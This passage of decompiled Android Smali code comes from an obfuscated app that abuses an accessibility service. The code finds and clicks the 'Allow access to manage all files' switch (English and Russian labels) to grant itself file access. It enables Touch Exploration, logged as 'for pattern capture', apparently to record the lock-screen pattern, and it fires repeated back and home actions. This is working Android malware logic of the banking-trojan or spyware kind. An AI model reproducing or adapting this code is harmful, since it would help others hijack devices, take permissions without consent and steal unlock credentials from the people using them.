    invoke-virtual {v15, v8}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;

    .line 681
    .line 682
    .line 683
    invoke-virtual {v15}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 684
    .line 685
    .line 686
    move-result-object v13

    .line 687
    invoke-static {v3, v13}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 688
    .line 689
    .line 690
    if-eqz v8, :cond_2bd

    .line 691
    .line 692
    invoke-static {v3, v7}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 693
    .line 694
    .line 695
    invoke-virtual {v6}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 696
    .line 697
    .line 698
    :cond_2b9
    :goto_2b9
    move/from16 v2, v16

    .line 699
    .line 700
    goto/16 :goto_3f3

    .line 701
    .line 702
    :cond_2bd
    invoke-static {v6}, Lo0;->d(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 703
    .line 704
    .line 705
    move-result v8

    .line 706
    if-nez v8, :cond_2ef

    .line 707
    .line 708
    const-string v13, "\ud83d\udcc1 Direct/Parent click failed, searching for clickable sibling container..."

    .line 709
    .line 710
    invoke-static {v3, v13}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 711
    .line 712
    .line 713
    invoke-virtual {v6}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 714
    .line 715
    .line 716
    move-result-object v13

    .line 717
    if-eqz v13, :cond_2ef

    .line 718
    .line 719
    invoke-virtual {v13}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    .line 720
    .line 721
    .line 722
    move-result v15

    .line 723
    if-eqz v15, :cond_2d9

    .line 724
    .line 725
    invoke-static {v13}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 726
    .line 727
    .line 728
    move-result v8

    .line 729
    goto :goto_2ec

    .line 730
    :cond_2d9
    invoke-virtual {v13}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 731
    .line 732
    .line 733
    move-result-object v15

    .line 734
    if-eqz v15, :cond_2ec

    .line 735
    .line 736
    invoke-virtual {v15}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    .line 737
    .line 738
    .line 739
    move-result v17

    .line 740
    if-eqz v17, :cond_2e9

    .line 741
    .line 742
    invoke-static {v15}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 743
    .line 744
    .line 745
    move-result v8

    .line 746
    :cond_2e9
    invoke-virtual {v15}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 747
    .line 748
    .line 749
    :cond_2ec
    :goto_2ec
    invoke-virtual {v13}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 750
    .line 751
    .line 752
    :cond_2ef
    invoke-virtual {v6}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 753
    .line 754
    .line 755
    if-eqz v8, :cond_2fc

    .line 756
    .line 757
    const-string v6, "\ud83d\udcc1 \u2705 Enabled file manager access via ID-based click"

    .line 758
    .line 759
    invoke-static {v3, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 760
    .line 761
    .line 762
    goto :goto_2b9

    .line 763
    :cond_2fa
    move/from16 v16, v13

    .line 764
    .line 765
    :cond_2fc
    const-string v6, "\ud83d\udcc1 Trying Method 2: Searching for text-based container..."

    .line 766
    .line 767
    invoke-static {v3, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 768
    .line 769
    .line 770
    const-string v6, "Allow access to manage all files"

    .line 771
    .line 772
    const-string v8, "Allow management of all files"

    .line 773
    .line 774
    const-string v13, "\u0420\u0430\u0437\u0440\u0435\u0448\u0438\u0442\u044c \u0434\u043e\u0441\u0442\u0443\u043f \u0434\u043b\u044f \u0443\u043f\u0440\u0430\u0432\u043b\u0435\u043d\u0438\u044f \u0432\u0441\u0435\u043c\u0438 \u0444\u0430\u0439\u043b\u0430\u043c\u0438"

    .line 775
    .line 776
    filled-new-array {v13, v6, v8}, [Ljava/lang/String;

    .line 777
    .line 778
    .line 779
    move-result-object v6

    .line 780
    move v8, v11

    .line 781
    :goto_30c
    if-ge v8, v2, :cond_3af

    .line 782
    .line 783
    aget-object v13, v6, v8

    .line 784
    .line 785
    invoke-virtual {v4, v13}, Landroid/view/accessibility/AccessibilityNodeInfo;->findAccessibilityNodeInfosByText(Ljava/lang/String;)Ljava/util/List;

    .line 786
    .line 787
    .line 788
    move-result-object v15

    .line 789
    if-eqz v15, :cond_3a5

    .line 790
    .line 791
    invoke-interface {v15}, Ljava/util/List;->isEmpty()Z

    .line 792
    .line 793
    .line 794
    move-result v17

    .line 795
    if-nez v17, :cond_3a5

    .line 796
    .line 797
    invoke-interface {v15}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    .line 798
    .line 799
    .line 800
    move-result-object v17

    .line 801
    :goto_320
    invoke-interface/range {v17 .. v17}, Ljava/util/Iterator;->hasNext()Z

    .line 802
    .line 803
    .line 804
    move-result v18

    .line 805
    if-eqz v18, :cond_391

    .line 806
    .line 807
    invoke-interface/range {v17 .. v17}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    .line 808
    .line 809
    .line 810
    move-result-object v18

    .line 811
    move-object/from16 v5, v18

    .line 812
    .line 813
    check-cast v5, Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 814
    .line 815
    new-instance v9, Ljava/lang/StringBuilder;

    .line 816
    .line 817
    const-string v10, "\ud83d\udcc1 Found text node: "

    .line 818
    .line 819
    invoke-direct {v9, v10}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 820
    .line 821
    .line 822
    invoke-virtual {v9, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 823
    .line 824
    .line 825
    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 826
    .line 827
    .line 828
    move-result-object v9

    .line 829
    invoke-static {v3, v9}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 830
    .line 831
    .line 832
    move-object v10, v5

    .line 833
    move v9, v11

    .line 834
    :goto_341
    if-ge v9, v2, :cond_38a

    .line 835
    .line 836
    if-eqz v10, :cond_38a

    .line 837
    .line 838
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    .line 839
    .line 840
    .line 841
    move-result v18

    .line 842
    if-eqz v18, :cond_37b

    .line 843
    .line 844
    new-instance v2, Ljava/lang/StringBuilder;

    .line 845
    .line 846
    const-string v11, "\ud83d\udcc1 Clicking clickable container for text: "

    .line 847
    .line 848
    invoke-direct {v2, v11}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 849
    .line 850
    .line 851
    invoke-virtual {v2, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 852
    .line 853
    .line 854
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 855
    .line 856
    .line 857
    move-result-object v2

    .line 858
    invoke-static {v3, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 859
    .line 860
    .line 861
    invoke-static {v10}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 862
    .line 863
    .line 864
    move-result v2

    .line 865
    if-eqz v2, :cond_37b

    .line 866
    .line 867
    if-eq v10, v5, :cond_367

    .line 868
    .line 869
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 870
    .line 871
    .line 872
    :cond_367
    invoke-interface {v15}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    .line 873
    .line 874
    .line 875
    move-result-object v2

    .line 876
    :goto_36b
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    .line 877
    .line 878
    .line 879
    move-result v3

    .line 880
    if-eqz v3, :cond_2b9

    .line 881
    .line 882
    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    .line 883
    .line 884
    .line 885
    move-result-object v3

    .line 886
    check-cast v3, Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 887
    .line 888
    invoke-virtual {v3}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 889
    .line 890
    .line 891
    goto :goto_36b

    .line 892
    :cond_37b
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 893
    .line 894
    .line 895
    move-result-object v2

    .line 896
    if-eq v10, v5, :cond_384

    .line 897
    .line 898
    invoke-virtual {v10}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 899
    .line 900
    .line 901
    :cond_384
    add-int/lit8 v9, v9, 0x1

    .line 902
    .line 903
    move-object v10, v2

    .line 904
    const/4 v2, 0x3

    .line 905
    const/4 v11, 0x0

    .line 906
    goto :goto_341

    .line 907
    :cond_38a
    const/4 v2, 0x3

    .line 908
    const/16 v5, 0x9

    .line 909
    .line 910
    const-wide/16 v9, 0x1f4

    .line 911
    .line 912
    const/4 v11, 0x0

    .line 913
    goto :goto_320

    .line 914
    :cond_391
    invoke-interface {v15}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    .line 915
    .line 916
    .line 917
    move-result-object v2

    .line 918
    :goto_395
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    .line 919
    .line 920
    .line 921
    move-result v5

    .line 922
    if-eqz v5, :cond_3a5

    .line 923
    .line 924
    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    .line 925
    .line 926
    .line 927
    move-result-object v5

    .line 928
    check-cast v5, Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 929
    .line 930
    invoke-virtual {v5}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 931
    .line 932
    .line 933
    goto :goto_395

    .line 934
    :cond_3a5
    add-int/lit8 v8, v8, 0x1

    .line 935
    .line 936
    const/4 v2, 0x3

    .line 937
    const/16 v5, 0x9

    .line 938
    .line 939
    const-wide/16 v9, 0x1f4

    .line 940
    .line 941
    const/4 v11, 0x0

    .line 942
    goto/16 :goto_30c

    .line 943
    .line 944
    :cond_3af
    const-string v2, "\ud83d\udcc1 Trying Method 3: Searching for first checkable node..."

    .line 945
    .line 946
    invoke-static {v3, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 947
    .line 948
    .line 949
    invoke-static {v4}, Lo0;->k(Landroid/view/accessibility/AccessibilityNodeInfo;)Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 950
    .line 951
    .line 952
    move-result-object v2

    .line 953
    if-eqz v2, :cond_3ed

    .line 954
    .line 955
    new-instance v5, Ljava/lang/StringBuilder;

    .line 956
    .line 957
    const-string v6, "\ud83d\udcc1 Found checkable node: "

    .line 958
    .line 959
    invoke-direct {v5, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 960
    .line 961
    .line 962
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    .line 963
    .line 964
    .line 965
    move-result-object v6

    .line 966
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 967
    .line 968
    .line 969
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 970
    .line 971
    .line 972
    move-result-object v5

    .line 973
    invoke-static {v3, v5}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 974
    .line 975
    .line 976
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->isChecked()Z

    .line 977
    .line 978
    .line 979
    move-result v5

    .line 980
    if-eqz v5, :cond_3dd

    .line 981
    .line 982
    invoke-static {v3, v7}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 983
    .line 984
    .line 985
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 986
    .line 987
    .line 988
    goto/16 :goto_2b9

    .line 989
    .line 990
    :cond_3dd
    invoke-static {v2}, Lo0;->d(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 991
    .line 992
    .line 993
    move-result v5

    .line 994
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 995
    .line 996
    .line 997
    if-eqz v5, :cond_3ed

    .line 998
    .line 999
    const-string v2, "\ud83d\udcc1 \u2705 Enabled file manager access via checkable node click"

    .line 1000
    .line 1001
    invoke-static {v3, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 1002
    .line 1003
    .line 1004
    goto/16 :goto_2b9

    .line 1005
    .line 1006
    :cond_3ed
    const-string v2, "\ud83d\udcc1 \u274c Failed to handle file manager access with all methods"

    .line 1007
    .line 1008
    invoke-static {v3, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 1009
    .line 1010
    .line 1011
    const/4 v2, 0x0

    .line 1012
    :goto_3f3
    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 1013
    .line 1014
    .line 1015
    if-eqz v2, :cond_40f

    .line 1016
    .line 1017
    const-string v2, "\ud83d\udcc1 \u2705 File access handled via NODES!"

    .line 1018
    .line 1019
    invoke-static {v12, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 1020
    .line 1021
    .line 1022
    const/4 v2, 0x0

    .line 1023
    iput-boolean v2, v14, Lvdc/xf/ml/H;->щшъζg:Z

    .line 1024
    .line 1025
    iput v2, v14, Lvdc/xf/ml/H;->wΛ:I

    .line 1026
    .line 1027
    new-instance v2, Ld;

    .line 1028
    .line 1029
    const/16 v3, 0x15

    .line 1030
    .line 1031
    invoke-direct {v2, v14, v3}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    .line 1032
    .line 1033
    .line 1034
    const-wide/16 v3, 0x1f4

    .line 1035
    .line 1036
    invoke-virtual {v0, v2, v3, v4}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 1037
    .line 1038
    .line 1039
    goto :goto_44a

    .line 1040
    :cond_40f
    iget v2, v14, Lvdc/xf/ml/H;->wΛ:I

    .line 1041
    .line 1042
    add-int/lit8 v2, v2, 0x1

    .line 1043
    .line 1044
    iput v2, v14, Lvdc/xf/ml/H;->wΛ:I

    .line 1045
    .line 1046
    const/4 v3, 0x3

    .line 1047
    if-lt v2, v3, :cond_426

    .line 1048
    .line 1049
    const-string v0, "\ud83d\udcc1 \u274c Failed to handle file access after 3 attempts, skipping..."

    .line 1050
    .line 1051
    invoke-static {v12, v0}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I

    .line 1052
    .line 1053
    .line 1054
    const/4 v2, 0x0

    .line 1055
    iput-boolean v2, v14, Lvdc/xf/ml/H;->щшъζg:Z

    .line 1056
    .line 1057
    iput v2, v14, Lvdc/xf/ml/H;->wΛ:I

    .line 1058
    .line 1059
    invoke-virtual {v14}, Lvdc/xf/ml/H;->fЦom()V

    .line 1060
    .line 1061
    .line 1062
    goto :goto_44a

    .line 1063
    :cond_426
    new-instance v2, Ljava/lang/StringBuilder;

    .line 1064
    .line 1065
    const-string v3, "\ud83d\udcc1 \u274c Failed to handle via nodes, retrying ("

    .line 1066
    .line 1067
    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1068
    .line 1069
    .line 1070
    iget v3, v14, Lvdc/xf/ml/H;->wΛ:I

    .line 1071
    .line 1072
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 1073
    .line 1074
    .line 1075
    const-string v3, "/3)..."

    .line 1076
    .line 1077
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 1078
    .line 1079
    .line 1080
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 1081
    .line 1082
    .line 1083
    move-result-object v2

    .line 1084
    invoke-static {v12, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 1085
    .line 1086
    .line 1087
    new-instance v2, Ld;

    .line 1088
    .line 1089
    const/16 v3, 0x9

    .line 1090
    .line 1091
    invoke-direct {v2, v14, v3}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    .line 1092
    .line 1093
    .line 1094
    const-wide/16 v3, 0x1f4

    .line 1095
    .line 1096
    invoke-virtual {v0, v2, v3, v4}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 1097
    .line 1098
    .line 1099
    :goto_44a
    return-void

    .line 1100
    :pswitch_44b
    move-wide v3, v9

    .line 1101
    move/from16 v16, v13

    .line 1102
    .line 1103
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1104
    .line 1105
    move/from16 v0, v16

    .line 1106
    .line 1107
    invoke-virtual {v14, v0}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1108
    .line 1109
    .line 1110
    iget-object v0, v14, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    .line 1111
    .line 1112
    new-instance v2, Ld;

    .line 1113
    .line 1114
    const/16 v5, 0x14

    .line 1115
    .line 1116
    invoke-direct {v2, v14, v5}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    .line 1117
    .line 1118
    .line 1119
    invoke-virtual {v0, v2, v3, v4}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 1120
    .line 1121
    .line 1122
    return-void

    .line 1123
    :pswitch_462
    invoke-static {v14}, Lvdc/xf/ml/H;->nyygι(Lvdc/xf/ml/H;)V

    .line 1124
    .line 1125
    .line 1126
    return-void

    .line 1127
    :pswitch_466
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1128
    .line 1129
    invoke-virtual {v14}, Lvdc/xf/ml/H;->еНgz()V

    .line 1130
    .line 1131
    .line 1132
    return-void

    .line 1133
    :pswitch_46c
    invoke-static {v14}, Lvdc/xf/ml/H;->iΙegδ(Lvdc/xf/ml/H;)V

    .line 1134
    .line 1135
    .line 1136
    return-void

    .line 1137
    :pswitch_470
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1138
    .line 1139
    invoke-virtual {v14}, Lvdc/xf/ml/H;->dt()V

    .line 1140
    .line 1141
    .line 1142
    return-void

    .line 1143
    :pswitch_476
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1144
    .line 1145
    invoke-virtual {v14}, Ljava/lang/Object;->getClass()Ljava/lang/Class;

    .line 1146
    .line 1147
    .line 1148
    :try_start_47b
    new-instance v0, Landroid/content/Intent;

    .line 1149
    .line 1150
    invoke-direct {v0, v7}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 1151
    .line 1152
    .line 1153
    invoke-virtual {v0, v6}, Landroid/content/Intent;->addCategory(Ljava/lang/String;)Landroid/content/Intent;

    .line 1154
    .line 1155
    .line 1156
    invoke-virtual {v0, v5}, Landroid/content/Intent;->setFlags(I)Landroid/content/Intent;

    .line 1157
    .line 1158
    .line 1159
    invoke-virtual {v14, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_489
    .catch Ljava/lang/Exception; {:try_start_47b .. :try_end_489} :catch_489

    .line 1160
    .line 1161
    .line 1162
    :catch_489
    return-void

    .line 1163
    :pswitch_48a
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1164
    .line 1165
    const/4 v0, 0x1

    .line 1166
    invoke-virtual {v14, v0}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1167
    .line 1168
    .line 1169
    invoke-virtual {v14, v8}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1170
    .line 1171
    .line 1172
    return-void

    .line 1173
    :pswitch_494
    invoke-static {v14}, Lvdc/xf/ml/H;->orРp(Lvdc/xf/ml/H;)V

    .line 1174
    .line 1175
    .line 1176
    return-void

    .line 1177
    :pswitch_498
    iget-boolean v0, v14, Lvdc/xf/ml/H;->щшъζg:Z

    .line 1178
    .line 1179
    if-eqz v0, :cond_4a7

    .line 1180
    .line 1181
    const-string v0, "\ud83d\udcc1 File access timeout, moving to next permission..."

    .line 1182
    .line 1183
    invoke-static {v12, v0}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 1184
    .line 1185
    .line 1186
    const/4 v2, 0x0

    .line 1187
    iput-boolean v2, v14, Lvdc/xf/ml/H;->щшъζg:Z

    .line 1188
    .line 1189
    invoke-virtual {v14}, Lvdc/xf/ml/H;->fЦom()V

    .line 1190
    .line 1191
    .line 1192
    :cond_4a7
    return-void

    .line 1193
    :pswitch_4a8
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1194
    .line 1195
    const/4 v0, 0x1

    .line 1196
    invoke-virtual {v14, v0}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1197
    .line 1198
    .line 1199
    return-void

    .line 1200
    :pswitch_4af
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1201
    .line 1202
    invoke-virtual {v14, v8}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1203
    .line 1204
    .line 1205
    return-void

    .line 1206
    :pswitch_4b5
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1207
    .line 1208
    invoke-virtual {v14}, Ljava/lang/Object;->getClass()Ljava/lang/Class;

    .line 1209
    .line 1210
    .line 1211
    :try_start_4ba
    new-instance v0, Landroid/content/Intent;

    .line 1212
    .line 1213
    invoke-direct {v0, v7}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 1214
    .line 1215
    .line 1216
    invoke-virtual {v0, v6}, Landroid/content/Intent;->addCategory(Ljava/lang/String;)Landroid/content/Intent;

    .line 1217
    .line 1218
    .line 1219
    invoke-virtual {v0, v5}, Landroid/content/Intent;->setFlags(I)Landroid/content/Intent;

    .line 1220
    .line 1221
    .line 1222
    invoke-virtual {v14, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_4c8
    .catch Ljava/lang/Exception; {:try_start_4ba .. :try_end_4c8} :catch_4c8

    .line 1223
    .line 1224
    .line 1225
    :catch_4c8
    return-void

    .line 1226
    :pswitch_4c9
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1227
    .line 1228
    const/4 v0, 0x1

    .line 1229
    invoke-virtual {v14, v0}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1230
    .line 1231
    .line 1232
    invoke-virtual {v14, v8}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1233
    .line 1234
    .line 1235
    return-void

    .line 1236
    :pswitch_4d3
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1237
    .line 1238
    invoke-virtual {v14, v8}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 1239
    .line 1240
    .line 1241
    return-void

    .line 1242
    :pswitch_4d9
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1243
    .line 1244
    :try_start_4db
    invoke-virtual {v14}, Landroid/accessibilityservice/AccessibilityService;->getServiceInfo()Landroid/accessibilityservice/AccessibilityServiceInfo;

    .line 1245
    .line 1246
    .line 1247
    move-result-object v0

    .line 1248
    if-nez v0, :cond_4e9

    .line 1249
    .line 1250
    const-string v0, "\ud83d\udd12 Cannot enable Touch Exploration: ServiceInfo is null"

    .line 1251
    .line 1252
    invoke-static {v12, v0}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I

    .line 1253
    .line 1254
    .line 1255
    goto :goto_523

    .line 1256
    :catch_4e7
    move-exception v0

    .line 1257
    goto :goto_519

    .line 1258
    :cond_4e9
    iget v2, v0, Landroid/accessibilityservice/AccessibilityServiceInfo;->flags:I

    .line 1259
    .line 1260
    or-int/lit8 v2, v2, 0x4

    .line 1261
    .line 1262
    iput v2, v0, Landroid/accessibilityservice/AccessibilityServiceInfo;->flags:I

    .line 1263
    .line 1264
    invoke-virtual {v14, v0}, Landroid/accessibilityservice/AccessibilityService;->setServiceInfo(Landroid/accessibilityservice/AccessibilityServiceInfo;)V

    .line 1265
    .line 1266
    .line 1267
    const-string v0, "\ud83d\udd12 \u2705 Touch Exploration ENABLED for pattern capture"

    .line 1268
    .line 1269
    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 1270
    .line 1271
    .line 1272
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    .line 1273
    .line 1274
    if-lt v0, v4, :cond_523

    .line 1275
    .line 1276
    new-instance v0, Landroid/graphics/Region;

    .line 1277
    .line 1278
    invoke-direct {v0}, Landroid/graphics/Region;-><init>()V

    .line 1279
    .line 1280
    .line 1281
    new-instance v2, Landroid/graphics/Rect;

    .line 1282
    .line 1283
    iget v3, v14, Lvdc/xf/ml/H;->ЕξΑu:I

    .line 1284
    .line 1285
    const/16 v18, 0x3

    .line 1286
    .line 1287
    add-int/lit8 v3, v3, -0x3

    .line 1288
    .line 1289
    iget v4, v14, Lvdc/xf/ml/H;->ψh:I

    .line 1290
    .line 1291
    add-int/lit8 v4, v4, -0x3

    .line 1292
    .line 1293
    const/4 v5, 0x0

    .line 1294
    invoke-direct {v2, v5, v5, v3, v4}, Landroid/graphics/Rect;-><init>(IIII)V

    .line 1295
    .line 1296
    .line 1297
    sget-object v3, Landroid/graphics/Region$Op;->UNION:Landroid/graphics/Region$Op;

    .line 1298
    .line 1299
    invoke-virtual {v0, v2, v3}, Landroid/graphics/Region;->op(Landroid/graphics/Rect;Landroid/graphics/Region$Op;)Z

    .line 1300
    .line 1301
    .line 1302
    invoke-static {v14, v0}, Lb;->g(Lvdc/xf/ml/H;Landroid/graphics/Region;)V
    :try_end_518
    .catch Ljava/lang/Exception; {:try_start_4db .. :try_end_518} :catch_4e7

    .line 1303
    .line 1304
    .line 1305
    goto :goto_523

    .line 1306
    :goto_519
    new-instance v2, Ljava/lang/StringBuilder;

    .line 1307
    .line 1308
    const-string v3, "\ud83d\udd12 Error enabling Touch Exploration: "

    .line 1309
    .line 1310
    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1311
    .line 1312
    .line 1313
    invoke-static {v0, v2, v12}, Ls0;->a(Ljava/lang/Exception;Ljava/lang/StringBuilder;Ljava/lang/String;)V

    .line 1314
    .line 1315
    .line 1316
    :cond_523
    :goto_523
    return-void

    .line 1317
    :pswitch_524
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1318
    .line 1319
    invoke-virtual {v14}, Lvdc/xf/ml/H;->sξχk()V

    .line 1320
    .line 1321
    .line 1322
    return-void

    .line 1323
    :pswitch_52a
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 1324
    .line 1325
    invoke-virtual {v14}, Ljava/lang/Object;->getClass()Ljava/lang/Class;

    .line 1326
    .line 1327
    .line 1328
    :try_start_52f
    new-instance v0, Landroid/content/Intent;

    .line 1329
    .line 1330
    invoke-direct {v0, v7}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 1331
    .line 1332
    .line 1333
    invoke-virtual {v0, v6}, Landroid/content/Intent;->addCategory(Ljava/lang/String;)Landroid/content/Intent;

    .line 1334
    .line 1335
    .line 1336
    invoke-virtual {v0, v5}, Landroid/content/Intent;->setFlags(I)Landroid/content/Intent;

    .line 1337
    .line 1338
    .line 1339
    invoke-virtual {v14, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_53d
    .catch Ljava/lang/Exception; {:try_start_52f .. :try_end_53d} :catch_53d

    .line 1340
    .line 1341
    .line 1342
    :catch_53d
    return-void

    :pswitch_data_53e
    .packed-switch 0x0
        :pswitch_52a
        :pswitch_524
        :pswitch_4d9
        :pswitch_4d3
        :pswitch_4c9
        :pswitch_4b5
        :pswitch_4af
        :pswitch_4a8
        :pswitch_498
        :pswitch_494
        :pswitch_48a
        :pswitch_476
        :pswitch_470
        :pswitch_46c
        :pswitch_466
        :pswitch_462
        :pswitch_44b
        :pswitch_25e
        :pswitch_25a
        :pswitch_246
        :pswitch_240
        :pswitch_22e
        :pswitch_1f2
        :pswitch_1e0
        :pswitch_139
        :pswitch_133
        :pswitch_4e
        :pswitch_39
        :pswitch_2a
    .end packed-switch
.end method
